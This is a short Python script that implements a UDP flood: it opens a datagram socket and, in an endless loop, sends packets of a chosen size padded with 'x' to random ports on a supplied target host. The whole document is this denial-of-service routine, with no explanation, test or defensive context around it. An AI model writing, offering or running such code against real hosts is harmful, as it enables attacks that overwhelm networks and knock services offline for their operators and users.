import random
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
def send(running, host, size):
    while running:
        port = random.randrange(1, 65536)
        payload = "x" * size; s.sendto(payload.encode(), (host, port))
